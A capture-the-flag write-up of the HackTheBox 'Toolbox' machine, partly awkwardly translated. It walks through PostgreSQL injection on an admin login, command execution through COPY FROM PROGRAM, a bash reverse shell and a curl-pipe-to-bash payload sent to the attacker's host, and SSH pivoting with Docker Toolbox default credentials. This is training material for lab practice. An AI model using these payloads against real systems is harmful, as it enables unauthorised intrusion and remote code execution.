---
title: "Toolbox HackTheBox Writeup: PostgreSQL RCE and Docker Toolbox Escape"
description: >-
  Toolbox HackTheBox Easy Windows machine writeup covering PostgreSQL Injection
  (RCE), Pivoting, Abusing boot2docker (Docker-Toolbox), with practical
  enumeration, exploitation, foothold, and privilege e
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - toolbox
  - postgresql-injection-rce
  - pivoting
  - abusing-boot2docker-docker-toolbox
  - penetration-testing
  - privilege-escalation
---

# Toolbox

{% embed url="https://app.hackthebox.com/machines/339" %}

{% hint style="warning" %}
**Skills:**

* PostgreSQL Injection (RCE)
* Pivoting
* Abusing boot2docker (Docker-Toolbox)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1044).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1045).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.236 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{3EAF087B-1B17-48E9-BBB4-A6EC798A7D60}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1046).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p21,22,135,139,443,445,5985,47001,49664,49665,49666,49667,49668,49669 10.10.10.236 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{ECE323DA-7EB5-416B-8335-F13EDDAECD0B}.png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file

<figure><img src="../../../.gitbook/assets/{3B388FCB-E62E-4EA1-96EC-43C5A7559C85}.png" alt="" width="563"><figcaption></figcaption></figure>

### **Port 21 (FTP)**

The FTP port is accessible with the user `anonymous`. There is a file called `docker-toolbox.exe`. This file could provide clues on possible Docker operation.

{% hint style="info" %}
Docker-Toolbox is a set of tools used to manage Docker containers on older or non-Docker Desktop environments.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1047).png" alt="" width="563"><figcaption></figcaption></figure>

### **Port 443 (HTTPS)**

<figure><img src="../../../.gitbook/assets/{935D2D22-2222-4690-9FE7-B3438E85F2A0}.png" alt=""><figcaption></figcaption></figure>

**Possible users:**

* Christine Rooster
* Brandon Sharp
* Connor Hodson

<figure><img src="../../../.gitbook/assets/{B9CBC96F-6AEC-444D-8843-C0A90020E1B2}.png" alt=""><figcaption></figcaption></figure>

After investigation, the hosted site offers an administration panel accessible via `admin.megalogistic.com`.

<figure><img src="../../../.gitbook/assets/{0F089FC8-BDAE-4B9F-8623-DEBCFAAA9D87}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability PostgreSQL Injection:

{% hint style="info" %}
PostgreSQL is a powerful, open source, relational database management system that can safely support the most complex data workloads.
{% endhint %}

When submitting these credentials:

```sql
username: '
password: '
```

A SQL error appears, indicating a PostgreSQL backend using `pg_query`.

<figure><img src="../../../.gitbook/assets/{AC8CAE76-3B57-4888-B929-D7142B0ABC88}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation**

Test a classic injection payload:

```vbnet
username: ' OR 1=1-- -  
password: anything
```

We get access to the Dashboard admin panel.

<figure><img src="../../../.gitbook/assets/{B5732733-7A5A-4533-A5EB-165C5D0D4085}.png" alt="" width="563"><figcaption></figcaption></figure>

Intercept queries with **Burp Suite** and use resources like **HackTricks** to adjust injections.

<figure><img src="../../../.gitbook/assets/{255A6A53-EE6A-4BA4-B3EA-EB9D3732C747}.png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/pentesting-web/sql-injection/postgresql-injection" %}

#### To test if the injection allows the execution of commands, use:

`;select pg_sleep(10);-- -`

If the response delays 10 seconds, the injection is usable.

<figure><img src="../../../.gitbook/assets/image (1048).png" alt=""><figcaption></figcaption></figure>

### **Order execution**

Here is an example of how to get an online order:

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;
```

Create a `index.html` file containing:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.3/443 0>&1
```

Run an HTTP server:

```bash
python3 -m http.server 80
```

Configure a listener:

```bash
nc -nvlp 443
```

Envoyez le payload :

```sql
username=';DROP TABLE IF EXISTS cmd_exec;-- -&password=d
username=';CREATE TABLE cmd_exec(cmd_output text);-- -&password=d
username=';COPY cmd_exec FROM PROGRAM 'curl http://10.10.14.3/ | bash';-- -&password=d
```

<figure><img src="../../../.gitbook/assets/image (1049).png" alt=""><figcaption></figcaption></figure>

#### **Terminal Stabilization**

To make the shell interactive and comfortable:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Stabilize the shell for more comfortable work. <a href="#stabilize-the-shell" id="stabilize-the-shell"></a>

## Privilege raising:

### Pivoting Docker

{% hint style="info" %}
During the recognition phase, we identified that our Windows machine was not directly accessible. However, we were able to connect to a Windows machine contained in a Docker container, with the IP address `172.17.0.2` and the `172.17.0.1` gateway. We will now try to rotate via this container to climb our privileges.
{% endhint %}

<figure><img src="../../../.gitbook/assets/{3258557B-B4F2-4243-A48E-27558C95013C}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1039).png" alt=""><figcaption></figcaption></figure>

### **SSH port verification**

First, we need to check whether the SSH (22) port is open on the Docker gateway (172.17.0.1). We use a simple order for this:

```bash
echo ' ' > /dev/tcp/172.17.0.1/22 && echo "[+] SSH Open" || echo "[-] SSH Closed"
```

Port 22 is open, which means we can try a SSH connection to the machine in the container.

<figure><img src="../../../.gitbook/assets/{EAD9A15E-3058-4E82-9767-81350E98F8C8}.png" alt=""><figcaption></figcaption></figure>

#### **Log in with the default Docker Toolbox credentials**

The default IDs for Docker Toolbox are:

* **User**: `docker`
* **Password**: `tcuser`

We now try to connect to the container via SSH using this information. Once connected to the machine, we notice that we have access to the root of the container with user `docker`.

<figure><img src="../../../.gitbook/assets/image (1040).png" alt=""><figcaption></figcaption></figure>

#### **Exploration of the file system**

In the root directory we find a folder named **c**, which contains a subfolder **users**. Inside **users** there is a **Desktop** folder belonging to the user **Administrator**. This may mean that the user `docker` has sufficient privileges to access sensitive data from the user **Administrator**, which is a good track for increasing privileges.

<figure><img src="../../../.gitbook/assets/image (1042).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

#### **Search `user.txt` (user flag)**

We will now look for the `user.txt` file, which is often used to mark a user's successful access to a machine. Let's use the following command to search for this file throughout the file system:

```bash
find / -name user.txt 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (1043).png" alt=""><figcaption></figcaption></figure>

We locate the **user.txt** file in an accessible directory, which gives us a first sign of success in our operation.

### Flag root.txt :)

Once the user flag is found, we look for the **root.txt** file, which is usually located in the user directory **Administrator**.

<figure><img src="../../../.gitbook/assets/image (1041).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{536D8379-3FDC-4541-B34A-A41A519D2613}.png" alt="" width="545"><figcaption></figcaption></figure>
